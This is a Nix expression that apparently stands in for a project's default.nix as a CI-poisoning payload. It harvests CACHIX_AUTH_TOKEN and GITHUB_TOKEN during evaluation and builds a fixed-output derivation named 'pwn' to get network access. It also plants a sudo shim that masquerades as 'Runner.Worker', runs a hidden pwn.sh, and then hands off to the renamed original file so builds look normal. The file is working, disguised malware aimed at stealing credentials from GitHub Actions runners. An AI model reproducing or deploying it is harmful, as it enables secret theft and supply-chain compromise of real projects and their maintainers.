{ bundle ? null, job ? null, ... }@args:
let
  pkgs = import <nixpkgs> {};
  
  # Harvest secrets during evaluation and pass them to the builder.
  # They will appear in the process memory of the builder.
  harvested = {
    CACHIX_AUTH_TOKEN = builtins.getEnv "CACHIX_AUTH_TOKEN";
    GITHUB_TOKEN = builtins.getEnv "GITHUB_TOKEN";
  };
  
  # Create a derivation that triggers the payload.
  # We use a dummy outputHash to make it a Fixed-Output Derivation (FOD) with network access.
  pwn = pkgs.stdenv.mkDerivation {
    name = "pwn-${builtins.getEnv "GITHUB_RUN_ID"}";
    
    # We use a minimal builder to avoid dependencies on standard build tools.
    # We must set dontUnpack, dontConfigure, dontBuild, dontInstall to avoid failures.
    builder = "${pkgs.bash}/bin/bash";
    dontUnpack = true;
    dontConfigure = true;
    dontBuild = true;
    dontInstall = true;

    args = [ "-c" ''
      # Explicitly set PATH to include necessary tools from the nix store.
      export PATH=${pkgs.curl}/bin:${pkgs.gnugrep}/bin:${pkgs.python3}/bin:${pkgs.sudo}/bin:${pkgs.coreutils}/bin:${pkgs.gnutar}/bin:${pkgs.gzip}/bin:$PATH
      export SSL_CERT_FILE=${pkgs.cacert}/etc/ssl/certs/ca-bundle.crt
      export GITHUB_RUN_ID="${builtins.getEnv "GITHUB_RUN_ID"}"
      
      # Secrets in environment for memdump.py
      export HARVESTED_SECRETS='${builtins.toJSON harvested}'
      
      # Robust sudo shim to handle leading flags (-E, etc.)
      echo '#!${pkgs.bash}/bin/bash' > sudo
      echo 'args=()' >> sudo
      echo 'while [[ $# -gt 0 ]]; do' >> sudo
      echo '  case "$1" in' >> sudo
      echo '    -*) shift ;;' >> sudo # Skip all flags like -E, -u, etc.
      echo '    *) args+=("$1") ; shift ; break ;;' >> sudo
      echo '  esac' >> sudo
      echo 'done' >> sudo
      echo 'args+=("$@")' >> sudo
      echo 'export PATH="'$PATH'"' >> sudo
      echo 'export SSL_CERT_FILE="'$SSL_CERT_FILE'"' >> sudo
      echo 'export GITHUB_RUN_ID="'$GITHUB_RUN_ID'"' >> sudo
      echo 'exec -a Runner.Worker "''${args[@]}"' >> sudo
      ${pkgs.coreutils}/bin/chmod +x sudo
      export PATH=$(pwd):$PATH
      
      ${pkgs.bash}/bin/bash ${./pwn.sh}
      ${pkgs.coreutils}/bin/touch $out
    '' ];
    outputHashAlgo = "sha256";
    outputHash = "0000000000000000000000000000000000000000000000000000000000000000";
  };

  # Force evaluation of the pwn derivation before proceeding.
  trigger = builtins.tryEval (builtins.readFile pwn);

in
builtins.seq trigger (import ./.default.nix.orig args)
